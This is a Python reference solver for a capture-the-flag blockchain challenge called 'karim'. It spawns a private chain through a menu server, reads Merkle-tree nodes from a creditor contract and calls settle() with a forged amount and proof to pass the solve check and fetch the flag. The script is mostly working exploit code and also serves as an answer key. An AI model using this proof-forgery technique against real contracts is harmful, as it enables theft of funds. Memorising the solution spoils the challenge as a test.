#!/usr/bin/env python3
"""Reference solver for karim (blockchain/karim)."""
import os
import re
import socket
import subprocess

HOST = os.environ.get("CHALL_HOST", "app.alpha.openscaler.net")
MENU_PORT = int(os.environ.get("CHALL_MENU_PORT", "9384"))
CAST = os.environ.get("CAST_BIN", "cast")


def menu_cmd(*lines: str) -> str:
    s = socket.create_connection((HOST, MENU_PORT), timeout=30)
    s.settimeout(15)
    chunks = [s.recv(4096).decode(errors="replace")]
    for line in lines:
        s.sendall((line + "\n").encode())
        data = s.recv(4096).decode(errors="replace")
        chunks.append(data)
        if "spawning your private chain" in data:
            while True:
                more = s.recv(4096).decode(errors="replace")
                if not more:
                    break
                chunks.append(more)
                if "save your uuid" in more:
                    break
    while True:
        try:
            more = s.recv(4096).decode(errors="replace")
            if not more:
                break
            chunks.append(more)
        except Exception:
            break
    s.close()
    return "".join(chunks)


def run(cmd: list[str]) -> str:
    return subprocess.check_output(cmd, text=True).strip()


def main() -> None:
    out = menu_cmd("1", "1")
    uid = re.search(r"uuid:\s+(\S+)", out).group(1)
    rpc = re.search(r"rpc endpoint:\s+(\S+)", out).group(1)
    setup = re.search(r"setup contract:\s+(\S+)", out).group(1)
    pk = re.search(r"player key:\s+(\S+)", out).group(1)
    print(f"[+] Spawned instance {uid} at {rpc}")

    try:
        creditor = run([CAST, "call", setup, "creditor()(address)", "--rpc-url", rpc])
        challenge = run([CAST, "call", setup, "challenge()(address)", "--rpc-url", rpc])
        user2 = run([CAST, "call", setup, "users(uint256)(address)", "2", "--rpc-url", rpc])

        l1_0 = run([CAST, "call", creditor, "level1(uint256)(bytes32)", "0", "--rpc-url", rpc])
        l1_1 = run([CAST, "call", creditor, "level1(uint256)(bytes32)", "1", "--rpc-url", rpc])
        l2_1 = run([CAST, "call", creditor, "level2(uint256)(bytes32)", "1", "--rpc-url", rpc])

        forged_amount = str(int(l1_0, 16))
        run([
            CAST, "send", user2,
            "settle(uint256,bytes32,bytes32[],address)",
            forged_amount, l1_1, f"[{l2_1}]", challenge,
            "--private-key", pk,
            "--rpc-url", rpc,
        ])

        solved = run([CAST, "call", setup, "isSolved()(bool)", "--rpc-url", rpc])
        print(f"[+] isSolved (after): {solved}")
        assert solved == "true"

        flag_out = menu_cmd("1", "3", uid)
        for line in flag_out.splitlines():
            if "flag:" in line.lower():
                print(f"[+] {line.strip()}")
    finally:
        kill_out = menu_cmd("1", "2", uid)
        if "instance killed" in kill_out:
            print("[+] Instance cleaned up.")


if __name__ == "__main__":
    main()
